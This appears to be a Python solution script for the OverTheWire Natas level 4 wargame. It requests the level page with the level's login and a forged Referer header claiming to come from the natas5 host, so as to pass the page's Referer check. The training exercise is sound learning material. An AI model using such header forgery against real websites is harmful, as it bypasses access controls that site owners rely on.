import requests

def inspect():
    url = "http://natas4.natas.labs.overthewire.org/index.php"
    auth = ("natas4", "<password>")
    headers = {"Referer": "http://natas5.natas.labs.overthewire.org/"}
    response = requests.get(url=url, auth=auth, headers=headers)
    print(response.text)

inspect()